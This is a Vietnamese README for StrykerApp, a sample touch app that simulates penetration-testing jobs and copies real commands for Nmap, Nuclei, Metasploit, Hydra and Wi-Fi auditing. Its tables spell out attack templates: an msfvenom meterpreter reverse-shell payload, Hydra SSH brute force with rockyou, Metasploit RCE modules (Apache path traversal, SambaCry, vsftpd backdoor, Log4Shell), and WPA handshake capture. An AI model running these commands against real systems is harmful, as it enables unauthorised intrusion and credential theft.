# StrykerApp — bộ công cụ kiểm thử xâm nhập

QEAPP native mẫu (C freestanding, **ABI v8**, `org.vqeaf.stryker`) cho thiết bị
Debian ARM64: gói gọn Nmap, Metasploit, Nuclei, Hydra cùng kiểm tra Wi-Fi
(airodump-ng / wash / nmcli), Exploit Hub, VNC/SSH và mẫu lệnh tùy biến trong
một giao diện cảm ứng 6 thẻ trên canvas 720×1560.

## Giới hạn cần biết trước

- **ABI v6–v9 không có API chạy tiến trình** (`exec*`, `fork`, `system` đều
  không tồn tại trong `qeaf_api.h`). Vì vậy app **không** tự gọi Nmap/Hydra…
  thay vào đó:
  1. mọi thẻ sinh **dòng lệnh thật** cho công cụ Debian ARM64 tương ứng và nút
     **Sao chép** đưa lệnh vào clipboard hệ thống qua `qeaf_clip_set_text()`
     (ABI v8, `qeaf_os_services.h`) để dán vào terminal / SSH;
  2. nút **Chạy** khởi động **bộ mô phỏng cục bộ có nhãn `MÔ PHỎNG CỤC BỘ`**:
     engine `job_t` chạy theo từng bước 180 ms, phát dòng log giống công cụ
     thật và thêm phát hiện (finding) vào bảng — thuần xác định, không mạng,
     không tiến trình, dùng được trên màn hình cảm ứng và kiểm thử headless.
- Không có âm thanh, không có quyền mạng: app chỉ xin
  `ui.display`, `input.receive`, `storage.read`.
- Nút VNC/SSH trên thẻ Điều khiển chỉ bật/tắt trạng thái trong app và sao chép
  lệnh; việc mở phiên là của `x11vnc`/`sshd` trên thiết bị.

## Công cụ tích hợp

| Công cụ | Gói Debian | Lệnh app sinh ra |
| --- | --- | --- |
| Nmap 7.94 | `nmap 7.94-3+b1` | `nmap <preset> -oX - <target>` (5 preset: Nhanh, Toàn bộ, SYN ẩn, Dịch vụ, Lỗ hổng) |
| Nuclei 3.2.7 | `nuclei 3.2.7` | `nuclei -u http://<target> <preset>` (CVE, Cấu hình, Toàn bộ) |
| Metasploit 6.4 | `metasploit-framework 6.4.12` | `msfconsole -q -x "use <module>; set RHOSTS …; … run; exit"` |
| Hydra 9.5 | `hydra 9.5-1` | `hydra -l admin -P /usr/share/wordlists/rockyou.txt SSH://<target> -t 4` (SSH/FTP/HTTP) |
| airodump-ng / wash / nmcli | `aircrack-ng`, `reaver`, `network-manager` | chế độ Quét mạng / Kiểm tra / WPS / Bắt tay |
| x11vnc / OpenSSH | `x11vnc`, `openssh-server` | `x11vnc -display :0 -forever -shared -rfbauth /root/.vnc/passwd -rfbport 5900`, `ssh -p 22 root@<target> -o ConnectTimeout=5` |
| Mẫu tùy biến | `curl`, `enum4linux-ng`, `ffuf`, `metasploit-framework` (`msfvenom`), `testssl.sh` | xem bảng mẫu bên dưới |

Bộ gói Debian ARM64 gợi ý trên thiết bị:

```bash
apt install nmap metasploit-framework nuclei hydra aircrack-ng reaver \
            x11vnc openssh-server curl enum4linux-ng ffuf testssl.sh
```

### Bí danh mở rộng trong lệnh tùy biến

`expand_cmd()` thay `<target>` bằng mục tiêu hiện tại (mặc định
`192.168.1.10`, sửa qua bàn phím ảo) và `<lhost>` bằng IP nghe của thiết bị
(`LHOST` trong Exploit Hub dùng `192.168.1.50` cố định).

| # | Mẫu | Lệnh (sau khi thay bí danh) | Thẻ |
| --- | --- | --- | --- |
| 0 | HTTP Headers | `curl -skI http://<target>` | web |
| 1 | SMB Enum | `enum4linux-ng -A <target>` | smb |
| 2 | Dir Bust | `ffuf -u http://<target>/FUZZ -w /usr/share/wordlists/dirb/common.txt` | web |
| 3 | Reverse Shell | `msfvenom -p linux/arm64/meterpreter/reverse_tcp LHOST=<lhost> LPORT=4444 -f elf -o stryker.bin` | payload |
| 4 | TLS Audit | `testssl.sh --fast <target>` | tls |
| 5 | Nuclei Custom | `nuclei -u http://<target> -t /root/nuclei-templates/custom/ -silent` | web |

App khởi đầu với 4 mẫu (0–4) bật sẵn; nút **Thêm mẫu** mở dần mẫu 5 rồi 6
(`custom add n=5/6`, lần thứ ba `custom add full`).

## Giao diện

- **Thanh ứng dụng** (y 0–108): icon khiên + tiêu đề “StrykerApp”, phụ đề
  `Bộ công cụ kiểm thử xâm nhập • ABI v8`, chip `ĐÍCH • <target>` (chạm mở bàn
  phím ảo) và trạng thái `Sẵn sàng` / `Đang chạy • <pct>%`.
- **Thanh điều hướng** (y 1448–1560): 6 thẻ `Tổng quan, Quét, Wi-Fi, Exploit,
  Điều khiển, Tùy biến`, mỗi thẻ rộng 120 px, icon vẽ bằng primitive + nhãn.
- **Toast** nổi phía trên thanh điều hướng (y ≈ 1378) trong 2,2 giây.

### 1. Tổng quan (`TAB_DASH`)

- Thẻ đích `(24,120,672,124)` — chạm để sửa mục tiêu.
- 3 thẻ thống kê `(24+i*228,256,216,92)`: số phát hiện, số tác vụ đã xong, số
  phiên Metasploit.
- Thẻ phát hiện `(24,360,672,368)` — 6 dòng gần nhất, pill mức độ
  (Thông tin / Thấp / Trung bình / Rủi ro cao / Nghiêm trọng).
- 4 ô công cụ `(24+(i%2)*348,772+(i/2)*150,324,140)` — chạm để nhảy thẳng tới
  thẻ tương ứng (`stryker: tool Nmap` → thẻ Quét; Metasploit → Exploit;
  Nuclei → Quét; Hydra → Điều khiển).
- Danh sách hoạt động (tối đa 6 dòng) từ y 1112.

### 2. Quét (`TAB_SCAN`)

- Chip engine Nmap `(24,124,160,52)` / Nuclei `(196,124,160,52)`.
- Chip preset Nmap ở y 190 (x = 24/140/274/402/534) hoặc preset Nuclei
  (x = 24/126/262).
- Thẻ lệnh `(24,256,672,124)` hiển thị đúng dòng lệnh sẽ chạy/sao chép.
- Nút **Chạy quét** `(24,394,208,56)`, **Sao chép** `(256,394,208,56)`,
  **Dừng** `(488,394,208,56)`.
- Thẻ console tác vụ `(24,464,672,330)`: thanh tiến trình + 8 dòng log cuộn.
- Thẻ phát hiện `(24,810,672,608)`.

### 3. Wi-Fi (`TAB_WIFI`)

- 4 chip chế độ ở y 152: Quét mạng `(24,132)`, Kiểm tra `(168,128)`,
  WPS `(308,94)`, Bắt tay `(414,124)`.
- 5 thẻ mạng `(24,218+i*96,672,88)` — chạm chọn mạng cho chế độ Bắt tay:

  | # | SSID | BSSID | Kênh | Tín hiệu | Bảo mật | WPS |
  | --- | --- | --- | --- | --- | --- | --- |
  | 0 | Violet-Office | A4:2B:8C:11:4E:20 | 6 | −82 dBm | WPA3-SAE | không |
  | 1 | HomeNet_5G | 6C:5A:B0:92:1F:33 | 36 | −64 dBm | WPA2 | có |
  | 2 | CafeFreeWiFi | 00:1D:7E:9A:63:12 | 11 | −55 dBm | Mở | không |
  | 3 | LegacyAP | F8:1A:67:04:C4:9B | 1 | −41 dBm | WEP | không |
  | 4 | Corp-Guest | E0:3F:49:AA:7D:61 | 44 | −48 dBm | WPA2-EAP | không |

- Thẻ đánh giá `(24,704,672,192)`: nhận xét rủi ro + lệnh.
- Nút **Chạy kiểm tra** `(24,910)`, **Sao chép** `(256,910)`, **Dừng**
  `(488,910)`; console `(24,982,672,380)`; ghi chú pháp lý/vận hành ở y 1392.
- Lệnh theo chế độ:
  - Quét mạng: `nmcli -f SSID,BSSID,CH,SIGNAL,SECURITY dev wifi list ifname wlan0`
  - Kiểm tra: `airodump-ng wlan0mon --band abg -w /root/cap/wifi`
  - WPS: `wash -i wlan0mon --ignore-fcs`
  - Bắt tay: `airodump-ng -c <kênh> --bssid <BSSID> -w /root/cap/<SSID> wlan0mon`

### 4. Exploit Hub (`TAB_EXPLOIT`)

- 3 chip lọc ở y 124: Tất cả `(24,110)`, Exploit `(146,114)`, Auxiliary
  `(272,124)`. Khi lọc, module không khớp bị ẩn và danh sách dồn lên.
- Hàng module y = 190 + hàng×104, cao 96; thẻ mô tả `(24,822,672,288)`; nút
  Khai thác/Chạy module `(24,1126,208,56)`, Sao chép `(256,1126)`, Dừng
  `(488,1126)`; console `(24,1194,672,228)`.

  | # | Module | Loại | Cổng | CVE / Payload |
  | --- | --- | --- | --- | --- |
  | 0 | `exploit/multi/http/apache_normalize_path_rce` | exploit | 80 | CVE-2021-41773 • `linux/x64/meterpreter/reverse_tcp` |
  | 1 | `exploit/linux/samba/is_known_pipename` | exploit | 445 | CVE-2017-7494 • `linux/x64/meterpreter/reverse_tcp` |
  | 2 | `exploit/unix/ftp/vsftpd_234_backdoor` | exploit | 21 | CVE-2011-2523 • `linux/x64/shell_reverse_tcp` |
  | 3 | `auxiliary/scanner/ssh/ssh_login` | auxiliary | 22 | — |
  | 4 | `auxiliary/scanner/smb/smb_version` | auxiliary | 445 | — |
  | 5 | `exploit/multi/http/log4shell_header_injection` | exploit | 8080 | CVE-2021-44228 • `java/jsp_shell_reverse_tcp` |

- Chế độ lọc Auxiliary tự chọn module hiển thị đầu tiên (SSH, #3) nếu module
  đang chọn bị ẩn.

### 5. Điều khiển (`TAB_REMOTE`)

- **VNC** `(24,120,672,244)`: công tắc `(600,128,76,40)` → `vnc on/off`, nút
  bật/tắt `(44,292,200,52)`, Sao chép `(256,292,220,52)`.
- **SSH** `(24,378,672,244)`: công tắc `(600,386,76,40)` → `ssh on/off`, nút
  `(44,550,200,52)`, Sao chép `(256,550,220,52)`.
- **Hydra** `(24,636,672,444)`: chip dịch vụ y 680 — SSH `(44,92)`, FTP
  `(148,86)`, HTTP `(246,100)`; nút Chạy Hydra `(44,796,200,52)`, Sao chép
  `(256,796,220,52)`, Dừng `(488,796,160,52)`; tiến trình y 864; console y 886.
- Thẻ phát hiện `(24,1094,672,326)`.

### 6. Tùy biến (`TAB_CUSTOM`)

- Nút **Thêm mẫu** `(536,112,160,48)`; hàng mẫu y = 176 + i×94, cao 86, công
  tắc bật/tắt `(600, ty+23, 76, 40)`; chạm hàng để chọn.
- Thẻ lệnh `(24,748,672,204)`: lệnh đầy đủ sau khi thay bí danh, ghi chú
  bật/tắt và ghi chú thiết bị.
- Nút **Chạy mẫu** `(24,966)`, **Sao chép** `(256,966)`, **Dừng** `(488,966)`;
  console `(24,1038,672,350)`.

### Bàn phím ảo mục tiêu

- Mở từ chip đích trên thanh ứng dụng `(620,60)` hoặc thẻ đích ở Tổng quan;
  tấm phím từ y 820, chạm vùng tối phía trên (y < 820) để huỷ.
- Lưới 10 cột × 60 px, cao 72, cách 8 px: hàng 0–3 `1234567890`,
  `.-_:/abcde`, `fghijklmno`, `pqrstuvwxy`; hàng 4: `z`, **Xoá** `(92,196)`,
  **Huỷ** `(296,196)`, **Xong** `(500,196)` (màu nhấn).
- Chỉ áp dụng khi bấm **Xong**; rỗng → `target empty` + toast, huỷ →
  `target cancel`, thành công → `target set <giá trị>` + toast
  “Đã đặt mục tiêu mới”.

## Engine tác vụ (mô phỏng cục bộ)

- `JOB_STEP_MS = 180`: mỗi bước cộng dồn `dt_ms`, đẩy một dòng log và tăng
  tiến trình; kết thúc ở 100%.
- Console giữ tối đa 8 dòng × 128 ký tự; finding lưu tối đa 16 mục; hoạt động
  lưu 6 mục.
- Đang chạy mà bấm Chạy tác vụ khác → log `stryker: busy` + toast cảnh báo,
  không ghi đè tác vụ hiện tại; **Dừng** → `job cancel <tên>`, không có
  `job done`.
- Hoàn tất → `job done <tên> sc=<kịch bản> findings=<n>`; kịch bản exploit
  (không phải auxiliary) tăng bộ đếm phiên Metasploit.
- Log headless (tiền tố `[app] `):

  | Sự kiện | Dòng log |
  | --- | --- |
  | Khởi động | `stryker: create (ABI v8, Nmap/Metasploit/Nuclei/Hydra workbench)`, `stryker: start (4 tools, 6 modules, 5 wifi nets, 4 templates)` |
  | Chuyển thẻ | `stryker: tab <n>` (0–5) |
  | Bắt đầu tác vụ | `stryker: job start <nmap\|nuclei\|wifi\|exploit\|hydra\|custom> sc=<n> target=<t>`, `stryker: cmd <lệnh>` |
  | Sao chép | `stryker: copy <tên> rc=<0\|-1> len=<n>` |
  | Điều khiển | `stryker: vnc on\|off`, `stryker: ssh on\|off`, `stryker: hydra service select=<SSH\|FTP\|HTTP>` |
  | Tùy biến | `stryker: custom add n=<n>\|full`, `custom toggle i=<i> on=<0\|1>`, `custom run=<tên>`, `custom disabled` |
  | Kết thúc | `stryker: stop` |

## Điều khiển nhanh (toạ độ canvas 720×1560)

| Vùng | Toạ độ |
| --- | --- |
| Thẻ điều hướng 0–5 | `(60 + n×120, 1500)` |
| Chip đích (mở bàn phím) | `(620, 60)` hoặc thẻ đích `(360, 182)` |
| Quét: Chạy / Sao chép / Dừng | `(128,422)` / `(360,422)` / `(592,422)` |
| Wi-Fi: Chạy / Sao chép / Dừng | `(128,938)` / `(360,938)` / `(592,938)` |
| Exploit: Khai thác / Sao chép / Dừng | `(128,1154)` / `(360,1154)` / `(592,1154)` |
| Điều khiển: công tắc VNC / SSH | `(640,148)` / `(640,406)` |
| Điều khiển: Sao chép VNC / SSH | `(360,318)` / `(360,576)` |
| Hydra: Chạy / Sao chép / Dừng | `(128,822)` / `(360,822)` / `(568,822)` |
| Tùy biến: Thêm mẫu / Chạy / Dừng | `(616,136)` / `(128,994)` / `(592,994)` |

## Build

```powershell
.\.venv\Scripts\python.exe sdk\cli\qeaf.py build "examples\stryker-qeapp-native" --config release --target x86_64
.\.venv\Scripts\python.exe sdk\cli\qeaf.py validate "examples\stryker-qeapp-native\build\releases\stryker-x86_64.qeapp"

# arm64 cho thiết bị LinuxViolet (mặc định manifest) -> build\releases\stryker.qeapp
.\.venv\Scripts\python.exe sdk\cli\qeaf.py build "examples\stryker-qeapp-native" --config release
```

Kết quả: `stryker.qeapp` (arm64, thiết bị) và `stryker-x86_64.qeapp` (host);
cả hai qua `qeaf validate` → `QEAPP package valid`.

Chạy tương tác trong simulator:

```powershell
build\qeapp-simulator\qeaf-sim.exe examples\stryker-qeapp-native\build\releases\stryker-x86_64.qeapp --device violet --ui
```

Chạy headless với tick và chạm xác định (chạm được chèn sau `start()`, trước
vòng tick; toạ độ canvas):

```powershell
$env:QEAF_HEADLESS = "1"
$env:QEAF_TICK_MS = "100"
$env:QEAF_TEST_TICKS = "20"
$env:QEAF_TEST_TOUCHES = "180,1500,1;180,1500,0;128,422,1;128,422,0"   # thẻ Quét -> Chạy quét
build\qeapp-host\qeaf-run-host.exe <thư-mục-đã-giải-nén>
```

Ví dụ kịch bản (log kỳ vọng):

| Kịch bản | `QEAF_TEST_TOUCHES` | Tick | Log chính |
| --- | --- | --- | --- |
| Quét Nmap nhanh | `180,1500,1;180,1500,0;128,422,1;128,422,0` | 20 | `cmd nmap -T4 -F -Pn -oX - <target>`, `job done nmap sc=0 findings=3` |
| Nuclei Cấu hình | `180,1500,1;180,1500,0;270,150,1;270,150,0;180,150,1;180,150,0;128,422,1;128,422,0` | 20 | `engine nuclei`, `nuclei preset=1`, `job done nuclei sc=1 findings=3` |
| Wi-Fi bắt tay | `300,1500,1;300,1500,0;470,178,1;470,178,0;128,938,1;128,938,0` | 22 | `wifi mode select=3`, `job done wifi sc=3 findings=1` |
| Exploit Apache | `240,1500,1;240,1500,0;128,1154,1;128,1154,0` | 24 | `job done exploit sc=0 findings=1` |
| Lọc Auxiliary + chạy | `240,1500,1;240,1500,0;330,150,1;330,150,0;360,342,1;360,342,0;360,240,1;360,240,0;128,1154,1;128,1154,0` | 16 | `msf filter=2`, `msf select i=4`, `msf select i=3`, `job done exploit sc=3 findings=1` |
| VNC + SSH + Hydra | `360,1500,1;360,1500,0;640,148,1;640,148,0;640,406,1;640,406,0;360,318,1;360,318,0;360,576,1;360,576,0;128,822,1;128,822,0` | 22 | `vnc on`, `ssh on`, `copy VNC rc=0 len=76`, `copy SSH rc=0 len=47`, `job done hydra sc=0 findings=1` |
| Mẫu TLS Audit | `480,1500,1;480,1500,0;128,994,1;128,994,0` | 20 | `custom run=TLS Audit`, `job done custom sc=4 findings=1` |
| Bàn phím: gõ `1` rồi Xong | thẻ đích → phím `1` → `598,1368` | 3 | `target edit`, `target set …` |

`qeaf-run-host.exe` nhận **thư mục đã giải nén** (truyền thẳng `.qeapp` có thể
hỏng ở bước `tar.exe`):

```powershell
tar.exe -xf examples\stryker-qeapp-native\build\releases\stryker.qeapp -C tmp\stryker-extract
```

## Kiểm thử

```powershell
.\.venv\Scripts\python.exe examples\stryker-qeapp-native\tests\test_project.py -v
```

13 test (≈27 giây): manifest/module (ABI v8 chỉ import `qeaf_app_api_v8`, 8
export, marker lệnh/module trong `app.qen`), nguồn sinh lệnh cho đủ công cụ
(không `system`/`popen`/`execv`/`fork`/`posix_spawn`, dùng
`qeaf_clip_set_text`), font Roboto 4-bit + icon, gói release/debug (validate,
không lọt `tools/`/`tests/`), rebuild module từ nguồn khi thiếu, và 8 test
headless chạy thật qua `qeaf-run-host` (điều hướng, Nmap/Nuclei, Wi-Fi,
Exploit + lọc, VNC/SSH/Hydra, mẫu tùy biến, sao chép/bận/huỷ, bàn phím ảo).

## Tài nguyên & công cụ sinh

| File | Sinh bởi | Ghi chú |
| --- | --- | --- |
| `src/font_data.c/.h` | `tools/make_font.py` | Roboto (Google Fonts, OFL) raster 4-bit, 303 glyph phủ tiếng Việt + Latin; face body 22 px / title 30 px; không dùng font pixel |
| `assets/icon.rgba`, `assets/icon.png` | `tools/make_icon.py` | icon 64×64 BGRA (16 512 byte) + PNG 256×256 |
| `src/main.c` | — | toàn bộ app: dữ liệu bảng, dựng lệnh, job engine, vẽ 6 thẻ + bàn phím, hành động cảm ứng |
| `src/libc.c` | — | `memcpy`/`memset` tối thiểu |
| `compiler/qecompile.py` | — | launcher biên dịch dùng SDK |

Chữ được blend vào buffer 720×40 rồi blit bằng `->blit_pixels`; icon vẽ bằng
`fill_rounded_rect`/primitive nên gói không phụ thuộc thư viện ngoài.

## Cấu trúc

```text
src/main.c             app hoàn chỉnh (≈3 100 dòng)
src/libc.c             memcpy/memset
src/font_data.c/.h     atlas Roboto 4-bit (sinh bởi tools/make_font.py)
assets/                icon.rgba + icon.png
tools/make_font.py     sinh font_data.c/.h từ fonts/Roboto/static
tools/make_icon.py     sinh icon.rgba + icon.png
manifest.json          ABI v8, quyền ui.display + input.receive + storage.read
packaging/package.json tên gói "stryker"
compiler/qecompile.py  launcher build
tests/test_project.py  13 test tĩnh + headless
```
